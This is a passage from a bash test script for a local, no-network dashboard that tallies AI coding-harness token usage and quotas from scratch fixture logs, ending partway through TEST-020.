#!/usr/bin/env bash
#
# Test: aai-live-status
# (docs/specs/SPEC-0114-spec-live-status-dashboard.md, TEST-001..020, 024..039)
#
# Verifies .aai/scripts/generate-live-status.mjs — the optional, zero-token,
# zero-network live-status dashboard generator — plus its per-harness parser
# registry (.aai/scripts/live-parsers/{registry,claude-code,codex,gemini-cli}.mjs),
# the statusline/hook tap writer (.aai/scripts/live-spool.sh), and the
# convenience launcher (.aai/scripts/aai-live.sh).
#
# ALL fixtures are scratch temp-dir "home" directories standing in for
# os.homedir() via --home / --spool-dir / --cache — the real ~/.claude,
# ~/.codex, ~/.gemini and the real docs/ai/ tree are NEVER touched (except
# TEST-019's SEAM2 fixture, itself a scratch git repo, never the real repo).
#
# TEST-021 (layer-profiles), TEST-022 (hygiene-pack suite-map row) and
# TEST-023 (ps1-quality) are owned by their existing suites, not this file.
#
# bash 3.2 compatible (no ${var^^}, no declare -A).
#
# Usage:
#   bash tests/skills/test-aai-live-status.sh                 # run all
#   bash tests/skills/test-aai-live-status.sh test_004_claude_code_dedup
#
# Exit codes: 0 pass | 1 fail | 42 skipped (missing deps)

set -euo pipefail
export AAI_RESIDUE_IN_TEST=1 # no PR step record from a test, see lib/pr-timing.mjs

TEST_NAME="aai-live-status"
TEST_DIR=""
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# Pipe-free payload assertions (spec-assertions-must-not-die-on-their-own-payload).
# shellcheck source=lib/assert-payload.sh
. "$SCRIPT_DIR/lib/assert-payload.sh"
PROJECT_ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"
GEN="$PROJECT_ROOT/.aai/scripts/generate-live-status.mjs"
SPOOL="$PROJECT_ROOT/.aai/scripts/live-spool.sh"
LIVE="$PROJECT_ROOT/.aai/scripts/aai-live.sh"
LIVE_PS1="$PROJECT_ROOT/.aai/scripts/aai-live.ps1"
LIVE_MJS="$PROJECT_ROOT/.aai/scripts/aai-live.mjs"
LIVE_NODE_TEST="$PROJECT_ROOT/tests/skills/lib/aai-live.test.mjs"
LIVE_PESTER="$PROJECT_ROOT/tests/skills/aai-live.Tests.ps1"
REGISTRY="$PROJECT_ROOT/.aai/scripts/live-parsers/registry.mjs"
CLAUDE_PARSER="$PROJECT_ROOT/.aai/scripts/live-parsers/claude-code.mjs"
CODEX_PARSER="$PROJECT_ROOT/.aai/scripts/live-parsers/codex.mjs"
GEMINI_PARSER="$PROJECT_ROOT/.aai/scripts/live-parsers/gemini-cli.mjs"
NOW="2026-08-08T12:00:00.000Z"

cleanup() {
  if [[ -n "${KEEP_TEST_DIR:-}" ]]; then echo "INFO: keeping fixture at $TEST_DIR"; return 0; fi
  if [[ -n "${TEST_DIR:-}" && -d "$TEST_DIR" ]]; then rm -rf "$TEST_DIR"; fi
}
trap cleanup EXIT

log_pass() { echo "PASS: $*"; }
log_fail() { echo "FAIL: $*" >&2; exit 1; }
log_skip() { echo "SKIP: $*"; exit 42; }
log_info() { echo "INFO: $*"; }

check_deps() {
  log_info "Checking dependencies..."
  command -v node >/dev/null 2>&1 || log_skip "node not found"
  [[ -f "$GEN" ]] || log_fail "generate-live-status.mjs not found: $GEN"
  [[ -f "$SPOOL" ]] || log_fail "live-spool.sh not found: $SPOOL"
  [[ -f "$LIVE" ]] || log_fail "aai-live.sh not found: $LIVE"
  log_pass "Dependencies checked"
}

setup_fixture() { TEST_DIR="$(mktemp -d "${TMPDIR:-/tmp}/aai-live-status-test.XXXXXX")"; }

mk_home() {  # mk_home <name> -> echoes fresh empty home dir
  local d="$TEST_DIR/$1"
  rm -rf "$d"
  mkdir -p "$d"
  printf '%s' "$d"
}

# --- output helpers -----------------------------------------------------------

OUT=""; EC=0; DATA=""; HTML=""
run_gen() {  # run_gen <home> [extra args...]
  local home="$1"; shift || true
  mkdir -p "$home/out"
  OUT="$home/gen-run.log"
  DATA="$home/out/live-status-data.json"
  HTML="$home/out/live-status.html"
  EC=0
  node "$GEN" --home "$home" --output "$HTML" --cache "$home/cache.json" \
    --spool-dir "$home/spool" --now "$NOW" "$@" > "$OUT" 2>&1 || EC=$?
}

node_get() {  # node_get <json-file> <expr-using-m>
  node -e '
    const fs=require("fs"); const m=JSON.parse(fs.readFileSync(process.argv[1],"utf8"));
    const expr=process.argv[2]; process.stdout.write(String(eval(expr)));
  ' "$1" "$2"
}

spool_line() {  # spool_line <home> <kind> <json>
  local home="$1" kind="$2" json="$3"
  mkdir -p "$home/spool"
  printf '%s' "$json" | AAI_LIVE_SPOOL_DIR="$home/spool" bash "$SPOOL" "$kind" >/dev/null
}

# ============================ TEST-001 (Spec-AC-01) ===========================
test_001_run_writes_both_outputs() {
  log_info "Test: a run against a fixture home writes both output files and exits 0..."
  local h; h="$(mk_home t001)"
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  [[ -f "$DATA" ]] || log_fail "data JSON missing: $DATA"
  [[ -f "$HTML" ]] || log_fail "html missing: $HTML"
  log_pass "TEST-001: both output files written, exit 0"
}

# ============================ TEST-002 (Spec-AC-01) ===========================
test_002_absent_home_all_absent() {
  log_info "Test: a home with no harness directory at all exits 0 and lists all three harnesses ABSENT..."
  local h; h="$(mk_home t002)"
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  local n; n="$(node_get "$DATA" 'm.degraded.length')"
  [[ "$n" == "3" ]] || log_fail "expected 3 degraded entries, got $n"
  [[ "$(node_get "$DATA" 'm.degraded.every(d=>/^ABSENT:/.test(d.reason))')" == "true" ]] || log_fail "every degraded reason must start with ABSENT:"
  local ids; ids="$(node_get "$DATA" 'm.degraded.map(d=>d.source).sort().join(",")')"
  [[ "$ids" == "claude-code,codex,gemini-cli" ]] || log_fail "expected all three harness ids, got: $ids"
  # Honesty invariant: an ABSENT harness dir means the spend is UNKNOWN, not a
  # verified zero. usage_today/usage_7d must be null, never a fabricated 0.
  [[ "$(node_get "$DATA" 'm.harnesses.every(h=>h.usage_today===null && h.usage_7d===null)')" == "true" ]] \
    || log_fail "every ABSENT harness must report usage_today/usage_7d as null, never 0"
  log_pass "TEST-002: absent home -> exit 0, all three harnesses ABSENT, usage null not 0"
}

# ============================ TEST-003 (Spec-AC-01) ===========================
test_003_no_network_imports() {
  log_info "Test: generator and parser sources import only node builtins, no http/https/fetch/net..."
  local f
  for f in "$GEN" "$CLAUDE_PARSER" "$CODEX_PARSER" "$GEMINI_PARSER" "$REGISTRY"; do
    if grep -Eq "require\(['\"](http|https|net|dgram|tls|dns)['\"]\)|from ['\"](node:)?(http|https|net|dgram|tls|dns)['\"]|[^A-Za-z_.]fetch\(|XMLHttpRequest" "$f"; then
      log_fail "network reference found in $f"
    fi
  done
  log_pass "TEST-003: no network imports/calls in generator or parser sources"
}

# ============================ TEST-004 (Spec-AC-02) ===========================
test_004_claude_code_dedup() {
  log_info "Test: a Claude Code fixture containing the same assistant line twice counts its usage exactly once..."
  local h; h="$(mk_home t004)"
  mkdir -p "$h/.claude/projects/proj"
  cat > "$h/.claude/projects/proj/s1.jsonl" <<'JSONL'
{"type":"assistant","sessionId":"s1","cwd":"/x/proj","timestamp":"2026-08-08T10:00:00.000Z","requestId":"req1","message":{"id":"msg1","model":"m","usage":{"input_tokens":100,"output_tokens":50,"cache_creation_input_tokens":0,"cache_read_input_tokens":0}}}
{"type":"assistant","sessionId":"s1","cwd":"/x/proj","timestamp":"2026-08-08T10:00:00.000Z","requestId":"req1","message":{"id":"msg1","model":"m","usage":{"input_tokens":100,"output_tokens":50,"cache_creation_input_tokens":0,"cache_read_input_tokens":0}}}
JSONL
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  local usage; usage="$(node_get "$DATA" "(m.harnesses.find(h=>h.id==='claude-code')||{}).usage_today")"
  [[ "$usage" == "150" ]] || log_fail "expected deduped usage_today=150 (100+50 once), got $usage"
  log_pass "TEST-004: duplicated Claude Code assistant line counted once (150 not 300)"
}

# ============================ TEST-005 (Spec-AC-02) ===========================
test_005_codex_cumulative_last() {
  log_info "Test: a Codex fixture with three token_count events reports the last cumulative total, not their sum..."
  local h; h="$(mk_home t005)"
  mkdir -p "$h/.codex/sessions/2026/08/08"
  cat > "$h/.codex/sessions/2026/08/08/rollout-1-abc.jsonl" <<'JSONL'
{"type":"session_meta","timestamp":"2026-08-08T09:00:00.000Z","payload":{"session_id":"cx1","cwd":"/x/codexproj"}}
{"type":"event_msg","timestamp":"2026-08-08T09:01:00.000Z","payload":{"type":"token_count","info":{"total_token_usage":{"input_tokens":10,"output_tokens":5,"cached_input_tokens":0}}}}
{"type":"event_msg","timestamp":"2026-08-08T09:02:00.000Z","payload":{"type":"token_count","info":{"total_token_usage":{"input_tokens":20,"output_tokens":10,"cached_input_tokens":0}}}}
{"type":"event_msg","timestamp":"2026-08-08T09:03:00.000Z","payload":{"type":"token_count","info":{"total_token_usage":{"input_tokens":30,"output_tokens":15,"cached_input_tokens":0}}}}
JSONL
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  local usage; usage="$(node_get "$DATA" "(m.harnesses.find(h=>h.id==='codex')||{}).usage_today")"
  # LAST event total = 30+15 = 45. Sum of all three would be 10+5+20+10+30+15=90.
  [[ "$usage" == "45" ]] || log_fail "expected last-cumulative usage_today=45 (not the 90-token sum), got $usage"
  log_pass "TEST-005: Codex reports the last cumulative total (45), never the sum (90)"
}

# ============================ TEST-006 (Spec-AC-02) ===========================
test_006_registry_refuses_malformed_entry() {
  log_info "Test: a registry entry missing a required contract field is refused with a named error..."
  local msg
  msg="$(node -e '
    import(process.argv[1]).then((mod) => {
      try {
        mod.registerParsers([{ id: "broken", roots: () => [], discover: () => [], parse: function* () {} }]);
        console.log("NO_THROW");
      } catch (e) {
        console.log("THROW:" + e.message);
      }
    });
  ' "$REGISTRY" 2>&1)"
  [[ "$msg" == THROW:* ]] || log_fail "expected a thrown named error, got: $msg"
  assert_payload_contains "$msg" "accumulation" "error must name the missing field (accumulation): $msg"
  log_pass "TEST-006: malformed registry entry refused with a named error: $msg"
}

# ============================ TEST-007 (Spec-AC-03) ============================
test_007_incremental_cutoff_unchanged() {
  log_info "Test: a second run over an unchanged corpus skips every session file, byte-identical aggregates..."
  local h; h="$(mk_home t007)"
  mkdir -p "$h/.claude/projects/proj"
  cat > "$h/.claude/projects/proj/s1.jsonl" <<'JSONL'
{"type":"assistant","sessionId":"s1","cwd":"/x/proj","timestamp":"2026-08-08T10:00:00.000Z","requestId":"req1","message":{"id":"msg1","model":"m","usage":{"input_tokens":10,"output_tokens":5,"cache_creation_input_tokens":0,"cache_read_input_tokens":0}}}
JSONL
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "cold run must exit 0: $(cat "$OUT")"
  local cold; cold="$(node_get "$DATA" "JSON.stringify(m.harnesses)")"
  local coldFiles; coldFiles="$(node_get "$DATA" 'm.scan.files_total')"

  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "warm run must exit 0: $(cat "$OUT")"
  local skipped; skipped="$(node_get "$DATA" 'm.scan.files_skipped_unchanged')"
  local warmFiles; warmFiles="$(node_get "$DATA" 'm.scan.files_total')"
  [[ "$skipped" == "$warmFiles" ]] || log_fail "expected files_skipped_unchanged ($skipped) == files_total ($warmFiles)"
  [[ "$warmFiles" == "$coldFiles" ]] || log_fail "corpus file count changed between runs: $coldFiles vs $warmFiles"
  local warm; warm="$(node_get "$DATA" "JSON.stringify(m.harnesses)")"
  [[ "$cold" == "$warm" ]] || log_fail "harness aggregates must be byte-identical across cold/warm runs"
  log_pass "TEST-007: unchanged corpus fully skipped on re-run, aggregates byte-identical"
}

# ============================ TEST-008 (Spec-AC-03) ============================
test_008_incremental_cutoff_appended() {
  log_info "Test: appending one line to one session file re-reads exactly that file and updates only its totals..."
  local h; h="$(mk_home t008)"
  mkdir -p "$h/.claude/projects/proj"
  cat > "$h/.claude/projects/proj/s1.jsonl" <<'JSONL'
{"type":"assistant","sessionId":"s1","cwd":"/x/proj","timestamp":"2026-08-08T10:00:00.000Z","requestId":"req1","message":{"id":"msg1","model":"m","usage":{"input_tokens":10,"output_tokens":5,"cache_creation_input_tokens":0,"cache_read_input_tokens":0}}}
JSONL
  cat > "$h/.claude/projects/proj/s2.jsonl" <<'JSONL'
{"type":"assistant","sessionId":"s2","cwd":"/x/proj","timestamp":"2026-08-08T10:00:00.000Z","requestId":"reqA","message":{"id":"msgA","model":"m","usage":{"input_tokens":1,"output_tokens":1,"cache_creation_input_tokens":0,"cache_read_input_tokens":0}}}
JSONL
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "cold run must exit 0: $(cat "$OUT")"

  sleep 1  # ensure a distinct mtime on the append (1s mtime resolution on some fs)
  cat >> "$h/.claude/projects/proj/s1.jsonl" <<'JSONL'
{"type":"assistant","sessionId":"s1","cwd":"/x/proj","timestamp":"2026-08-08T10:05:00.000Z","requestId":"req2","message":{"id":"msg2","model":"m","usage":{"input_tokens":100,"output_tokens":0,"cache_creation_input_tokens":0,"cache_read_input_tokens":0}}}
JSONL
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "warm run must exit 0: $(cat "$OUT")"
  local read_n; read_n="$(node_get "$DATA" 'm.scan.files_read')"
  local skipped_n; skipped_n="$(node_get "$DATA" 'm.scan.files_skipped_unchanged')"
  [[ "$read_n" == "1" ]] || log_fail "expected exactly 1 file re-read, got $read_n"
  [[ "$skipped_n" == "1" ]] || log_fail "expected exactly 1 file skipped (s2 unchanged), got $skipped_n"
  local usage; usage="$(node_get "$DATA" "(m.harnesses.find(h=>h.id==='claude-code')||{}).usage_today")"
  # s1: 15 + 100 = 115; s2: 2 -> total 117
  [[ "$usage" == "117" ]] || log_fail "expected updated total usage_today=117, got $usage"
  log_pass "TEST-008: appended file re-read exactly once, only its totals updated"
}

# ============================ TEST-009 (Spec-AC-04) ============================
test_009_gemini_usage_na() {
  log_info "Test: a Gemini CLI logs.json fixture yields usage null, rendered N/A, never a zero or estimate..."
  local h; h="$(mk_home t009)"
  mkdir -p "$h/.gemini/tmp/otherproj"
  cat > "$h/.gemini/tmp/otherproj/logs.json" <<'JSONL'
[{"sessionId":"g1","messageId":"m1","type":"user","message":"hi","timestamp":"2026-08-08T08:00:00.000Z"}]
JSONL
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  local today; today="$(node_get "$DATA" "(m.harnesses.find(h=>h.id==='gemini-cli')||{}).usage_today")"
  local d7; d7="$(node_get "$DATA" "(m.harnesses.find(h=>h.id==='gemini-cli')||{}).usage_7d")"
  [[ "$today" == "null" ]] || log_fail "gemini usage_today must be null, got $today"
  [[ "$d7" == "null" ]] || log_fail "gemini usage_7d must be null, got $d7"
  grep -q "gemini-cli" "$HTML" || log_fail "html must mention gemini-cli chip"
  # The spend tables carry an explicit gemini-cli row so the page can render
  # its N/A cell — the JSON stays honest with tokens: null (never a fabricated
  # 0, never a string), the row is simply never omitted.
  [[ "$(node_get "$DATA" "m.spend.today.some(s=>s.harness==='gemini-cli' && s.tokens===null)")" == "true" ]] \
    || log_fail "gemini-cli must appear in spend.today with tokens: null (never omitted, never a number)"
  [[ "$(node_get "$DATA" "m.spend.today.every(s=>s.harness!=='gemini-cli' || s.tokens===null)")" == "true" ]] \
    || log_fail "gemini-cli must never carry a numeric spend.today figure"
  [[ "$(node_get "$DATA" "m.spend.seven_day.some(s=>s.harness==='gemini-cli' && s.tokens===null)")" == "true" ]] \
    || log_fail "gemini-cli must appear in spend.seven_day with tokens: null"
  # Rendered page: Spec-AC-04's named observable is the literal N/A cell, not
  # just an honest null in the JSON — assert it actually reached the page.
  grep -q "N/A" "$HTML" || log_fail "html must render at least one N/A usage cell for the no-usage harness (Spec-AC-04)"
  log_pass "TEST-009: Gemini usage is null end-to-end, JSON null + rendered N/A, never a fabricated zero"
}

# ============================ TEST-010 (Spec-AC-04) ============================
test_010_all_parsers_reachable() {
  log_info "Test: all three parsers are reachable through the registry, each reports its own root and availability..."
  local h; h="$(mk_home t010)"
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  local ids; ids="$(node_get "$DATA" 'm.harnesses.map(h=>h.id).sort().join(",")')"
  [[ "$ids" == "claude-code,codex,gemini-cli" ]] || log_fail "expected all three harness ids, got: $ids"
  [[ "$(node_get "$DATA" 'm.harnesses.every(h=>typeof h.root==="string" && h.root.length>0)')" == "true" ]] || log_fail "every harness must report a non-empty root"
  [[ "$(node_get "$DATA" 'm.harnesses.every(h=>typeof h.available==="boolean")')" == "true" ]] || log_fail "every harness must report a boolean availability"
  log_pass "TEST-010: all three parsers reachable, each reports root + availability"
}

# ============================ TEST-011 (Spec-AC-06, SEAM 1) ====================
test_011_seam_tap_quotas_render() {
  log_info "Test: SEAM 1 — a statusline payload piped through live-spool.sh renders quotas in the page..."
  local h; h="$(mk_home t011)"
  spool_line "$h" statusline '{"session_id":"s1","cwd":"/x","model":"m","rate_limits":{"five_hour":{"used_percent":33,"resets_at":"2026-08-08T15:00:00Z"},"seven_day":{"used_percent":12,"resets_at":"2026-08-14T00:00:00Z"}}}'
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  [[ "$(node_get "$DATA" 'm.quotas.source')" == "tap" ]] || log_fail "quotas source must be tap"
  [[ "$(node_get "$DATA" 'm.quotas.five_hour.used_percent')" == "33" ]] || log_fail "five_hour used_percent must be 33"
  [[ "$(node_get "$DATA" 'm.quotas.seven_day.used_percent')" == "12" ]] || log_fail "seven_day used_percent must be 12"
  [[ "$(node_get "$DATA" 'm.quotas.seven_day.resets_at')" == "2026-08-14T00:00:00Z" ]] || log_fail "resets_at must round-trip"
  grep -q "33%" "$HTML" || log_fail "html must render the five_hour 33% figure"
  grep -q "12%" "$HTML" || log_fail "html must render the seven_day 12% figure"
  log_pass "TEST-011: SEAM 1 tap payload renders five_hour/seven_day used%% and resets_at"
}

# ============================ TEST-012 (Spec-AC-06) ============================
test_012_quotas_skip_no_tap() {
  log_info "Test: with no tap spool, quotas SKIP names the absent spool and install command, no percentage figure..."
  local h; h="$(mk_home t012)"
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  [[ "$(node_get "$DATA" 'm.quotas.source')" == "null" ]] || log_fail "quotas source must be null when no tap/session data exists"
  [[ "$(node_get "$DATA" 'typeof m.quotas.skip')" == "object" ]] || log_fail "quotas.skip must be present"
  assert_payload_contains_i "$(node_get "$DATA" 'm.quotas.skip.reason')" "spool" "skip reason must name the absent spool"
  assert_payload_contains "$(node_get "$DATA" 'm.quotas.skip.install')" "live-spool.sh" "skip install hint must name live-spool.sh"
  # Isolate the quotas section of the page and assert it carries no % figure.
  local quotasSection
  quotasSection="$(node -e '
    const fs=require("fs"); const h=fs.readFileSync(process.argv[1],"utf8");
    const s=h.indexOf("Official quotas"); const e=h.indexOf("Live sessions");
    process.stdout.write(h.slice(s, e>s?e:h.length));
  ' "$HTML")"
  assert_payload_contains "$quotasSection" "SKIP" "quotas section must render the word SKIP"
  assert_payload_not_contains "$quotasSection" "%" "quotas section must render no percentage figure when skipped"
  log_pass "TEST-012: quotas SKIP names the absent spool + install command, no percentage figure"
}

# ============================ TEST-013 (Spec-AC-06) ============================
test_013_codex_session_rate_limits() {
  log_info "Test: a Codex fixture carrying rate limits renders them attributed to the codex harness..."
  local h; h="$(mk_home t013)"
  mkdir -p "$h/.codex/sessions/2026/08/08"
  cat > "$h/.codex/sessions/2026/08/08/rollout-1-abc.jsonl" <<'JSONL'
{"type":"session_meta","timestamp":"2026-08-08T09:00:00.000Z","payload":{"session_id":"cx1","cwd":"/x/codexproj"}}
{"type":"event_msg","timestamp":"2026-08-08T09:02:00.000Z","payload":{"type":"token_count","info":{"total_token_usage":{"input_tokens":20,"output_tokens":10,"cached_input_tokens":0}},"rate_limits":{"primary":{"used_percent":42,"window_minutes":300,"resets_at":"2026-08-08T14:00:00.000Z"}}}}
JSONL
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  [[ "$(node_get "$DATA" 'm.quotas.source')" == "session:codex" ]] || log_fail "quotas source must be session:codex"
  [[ "$(node_get "$DATA" 'm.quotas.primary.used_percent')" == "42" ]] || log_fail "primary.used_percent must be 42"
  [[ "$(node_get "$DATA" 'm.quotas.primary.window_minutes')" == "300" ]] || log_fail "primary.window_minutes must be 300"
  [[ "$(node_get "$DATA" 'm.quotas.primary.resets_at')" == "2026-08-08T14:00:00.000Z" ]] || log_fail "primary.resets_at must round-trip"
  grep -q "codex" "$HTML" || log_fail "html must attribute the quota to codex"
  log_pass "TEST-013: Codex in-session rate limits attributed to codex with window + reset time"
}

# ============================ TEST-014 (Spec-AC-06, SEAM 1) ====================
test_014_seam_tap_whitelist() {
  log_info "Test: SEAM 1 — a payload carrying transcript_path and message is never spooled, whitelist holds..."
  local h; h="$(mk_home t014)"
  spool_line "$h" statusline '{"session_id":"s1","cwd":"/x","model":"m","transcript_path":"/secret/transcript.jsonl","message":"hello secret content","rate_limits":{"five_hour":{"used_percent":5,"resets_at":"z"}}}'
  [[ -f "$h/spool/statusline.jsonl" ]] || log_fail "spool file must be written"
  grep -q "transcript_path" "$h/spool/statusline.jsonl" && log_fail "transcript_path must never be spooled"
  grep -q "secret content" "$h/spool/statusline.jsonl" && log_fail "message must never be spooled"
  grep -q "session_id" "$h/spool/statusline.jsonl" || log_fail "whitelisted session_id must be spooled"
  grep -q "rate_limits" "$h/spool/statusline.jsonl" || log_fail "whitelisted rate_limits must be spooled"
  log_pass "TEST-014: SEAM 1 whitelist drops transcript_path/message, keeps declared keys only"
}

# ============================ TEST-015 (Spec-AC-07) ============================
test_015_liveness_hooks_and_heuristic() {
  log_info "Test: Stop/Notification hook lines produce finished/waiting-on-approval; no line -> mtime heuristic..."
  local h; h="$(mk_home t015)"
  mkdir -p "$h/.claude/projects/proj"
  cat > "$h/.claude/projects/proj/s.jsonl" <<'JSONL'
{"type":"assistant","sessionId":"s1","cwd":"/x/proj","timestamp":"2026-08-08T10:00:00.000Z","requestId":"r1","message":{"id":"m1","model":"m","usage":{"input_tokens":1,"output_tokens":1,"cache_creation_input_tokens":0,"cache_read_input_tokens":0}}}
{"type":"assistant","sessionId":"s2","cwd":"/x/proj","timestamp":"2026-08-08T10:00:00.000Z","requestId":"r2","message":{"id":"m2","model":"m","usage":{"input_tokens":1,"output_tokens":1,"cache_creation_input_tokens":0,"cache_read_input_tokens":0}}}
{"type":"assistant","sessionId":"s3","cwd":"/x/proj","timestamp":"2026-08-08T10:00:00.000Z","requestId":"r3","message":{"id":"m3","model":"m","usage":{"input_tokens":1,"output_tokens":1,"cache_creation_input_tokens":0,"cache_read_input_tokens":0}}}
JSONL
  spool_line "$h" hooks '{"session_id":"s1","hook_event_name":"Stop"}'
  spool_line "$h" hooks '{"session_id":"s2","hook_event_name":"Notification"}'
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  [[ "$(node_get "$DATA" "(m.live_sessions.find(s=>s.sessionId==='s1')||{}).state")" == "finished" ]] || log_fail "s1 must be finished"
  [[ "$(node_get "$DATA" "(m.live_sessions.find(s=>s.sessionId==='s2')||{}).state")" == "waiting-on-approval" ]] || log_fail "s2 must be waiting-on-approval"
  local s3state; s3state="$(node_get "$DATA" "(m.live_sessions.find(s=>s.sessionId==='s3')||{}).state")"
  assert_payload_contains "$s3state" "heuristic" "s3 (no spool line) must carry the literal word heuristic, got: $s3state"
  log_pass "TEST-015: hook-derived finished/waiting-on-approval badges; no-line session carries heuristic"
}

# ============================ TEST-016 (Spec-AC-08, SEAM 5) ====================
test_016_never_coupled_to_ride() {
  log_info "Test: SEAM 5 — close-work-item.mjs, autonomous-loop.sh, session-start.sh, workflows never reference generate-live-status..."
  local hits=0
  local f
  for f in "$PROJECT_ROOT/.aai/scripts/close-work-item.mjs" \
           "$PROJECT_ROOT/.aai/scripts/autonomous-loop.sh" \
           "$PROJECT_ROOT/hooks/session-start.sh"; do
    [[ -f "$f" ]] || continue
    if grep -q "generate-live-status" "$f"; then
      log_info "unexpected reference in $f"
      hits=1
    fi
  done
  if [[ -d "$PROJECT_ROOT/.github/workflows" ]]; then
    if grep -rl "generate-live-status" "$PROJECT_ROOT/.github/workflows" >/dev/null 2>&1; then
      log_info "unexpected reference under .github/workflows"
      hits=1
    fi
  fi
  [[ "$hits" == 0 ]] || log_fail "generate-live-status must never be referenced by a ride-path surface"
  log_pass "TEST-016: SEAM 5 — zero ride-path references to generate-live-status"
}

# ============================ TEST-017 (Spec-AC-08) ============================
test_017_product_doc_install_uninstall() {
  log_info "Test: the product doc documents install and uninstall for the tap and the hooks..."
  local doc="$PROJECT_ROOT/docs/product/live-status-dashboard.md"
  [[ -f "$doc" ]] || log_fail "product doc not found: $doc"
  grep -qi "install" "$doc" || log_fail "product doc must document install"
  grep -qi "uninstall" "$doc" || log_fail "product doc must document uninstall"
  grep -q "live-status-hooks.json" "$doc" || log_fail "product doc must reference the hooks overlay"
  grep -qi "statusline" "$doc" || log_fail "product doc must document the statusline tap"
  node -e '
    import(process.argv[1]).then(async (mod) => {
      const missing = mod.missingProductSections(require("fs").readFileSync(process.argv[2], "utf8"));
      if (missing.length) { console.error("MISSING:" + missing.join(",")); process.exit(1); }
      process.exit(0);
    }).catch((e) => { console.error("ERR:" + e.message); process.exit(1); });
  ' "$PROJECT_ROOT/.aai/scripts/lib/product-doc.mjs" "$doc" \
    || log_fail "product doc fails the D2 placeholder predicate (missingProductSections)"
  log_pass "TEST-017: product doc documents install/uninstall and passes the placeholder predicate"
}

# ============================ TEST-018 (Spec-AC-10, SEAM 3) ====================
test_018_seam_html_matches_data() {
  log_info "Test: SEAM 3 — every KPI in the page equals the same field in the data JSON, no external/network ref..."
  local h; h="$(mk_home t018)"
  mkdir -p "$h/.claude/projects/proj"
  cat > "$h/.claude/projects/proj/s.jsonl" <<'JSONL'
{"type":"assistant","sessionId":"s1","cwd":"/x/proj","timestamp":"2026-08-08T10:00:00.000Z","requestId":"r1","message":{"id":"m1","model":"m","usage":{"input_tokens":7,"output_tokens":3,"cache_creation_input_tokens":0,"cache_read_input_tokens":0}}}
JSONL
  run_gen "$h"
  [[ "$EC" == 0 ]] || log_fail "must exit 0: $(cat "$OUT")"
  local usage; usage="$(node_get "$DATA" "(m.harnesses.find(h=>h.id==='claude-code')||{}).usage_today")"
  [[ "$usage" == "10" ]] || log_fail "expected usage_today=10, got $usage"
  grep -q ">10<" "$HTML" || log_fail "html must render the exact spend figure (10) matching the data JSON"
  # BLOCKING-1 fix: the old guard was `grep -qi "<script "` (trailing space),
  # which never matches the common `<script>` / `<script src=...>` forms —
  # it would not have caught the actual injection this suite ships against
  # in TEST-030. Match the tag with no trailing-space assumption.
  grep -qi "<script" "$HTML" && log_fail "html must carry no <script> tag (no external/network reference)"
  grep -qi "http://" "$HTML" && log_fail "html must carry no http:// reference"
  grep -qi "https://" "$HTML" && log_fail "html must carry no https:// reference"
  log_pass "TEST-018: SEAM 3 — HTML KPI matches data JSON exactly, no external/network reference"
}

# ============================ TEST-019 (Spec-AC-11, SEAM 2) ====================
test_019_seam_git_and_docs_audit_clean() {
  log_info "Test: SEAM 2 — after a generator run, git status --porcelain and docs-audit report nothing/no non-canon entry..."
  command -v git >/dev/null 2>&1 || log_skip "git not found"
  local d="$TEST_DIR/t019repo"
  mkdir -p "$d/.aai/system"
  cp "$PROJECT_ROOT/.aai/system/DOCS_AI_CANON.list" "$d/.aai/system/DOCS_AI_CANON.list"
  cp "$PROJECT_ROOT/.gitignore" "$d/.gitignore"
  git init -q -b main "$d" 2>/dev/null || git -c init.defaultBranch=main init -q "$d"
  git -C "$d" config user.email test@example.com
  git -C "$d" config user.name test
  git -C "$d" add -A
  git -C "$d" commit -q -m init >/dev/null
  # docs/ai/ itself is deliberately NOT committed here (an untracked empty dir
  # is invisible to git and to the non-canon scan alike) — only the generator's
  # writes into it are under test.

  local home; home="$(mk_home t019home)"
  node "$GEN" --home "$home" --output "$d/docs/ai/live-status.html" --cache "$d/cache.json" \
    --spool-dir "$d/docs/ai/live" --now "$NOW" > "$d/gen.log" 2>&1 || log_fail "generator must exit 0: $(cat "$d/gen.log")"
  spool_line "$home" statusline '{"session_id":"s1"}'
  cp "$home/spool/statusline.jsonl" "$d/docs/ai/live/statusline.jsonl" 2>/dev/null || true
  mkdir -p "$d/docs/ai/live"
  : > "$d/docs/ai/live/statusline.jsonl"

  local porcelain; porcelain="$(git -C "$d" status --porcelain -- docs/ai)"
  [[ -z "$porcelain" ]] || log_fail "git status --porcelain must report nothing under docs/ai, got: $porcelain"

  local noncanon
  noncanon="$(node -e '
    import(process.argv[1]).then((mod) => {
      const res = mod.docsAiNonCanonFor(process.argv[2], {});
      console.log(JSON.stringify(res));
    });
  ' "$PROJECT_ROOT/.aai/scripts/lib/docs-audit-core.mjs" "$d")"
  [[ "$noncanon" == "[]" ]] || log_fail "docs-audit must report no docs/ai non-canonical entry, got: $noncanon"
  log_pass "TEST-019: SEAM 2 — git status clean and docs-audit reports no non-canonical docs/ai entry"
}

# ============================ TEST-020 (Spec-AC-05) ============================
test_020_no_hardcoded_home() {
  log_info "Test: no hardcoded home path string; every root built via os.homedir + path.join; degraded names location..."
  local f
  for f in "$CLAUDE_PARSER" "$CODEX_PARSER" "$GEMINI_PARSER" "$GEN"; do
    if grep -Eq "/Users/[A-Za-z]|/home/[A-Za-z]|C:\\\\\\\\Users" "$f"; then
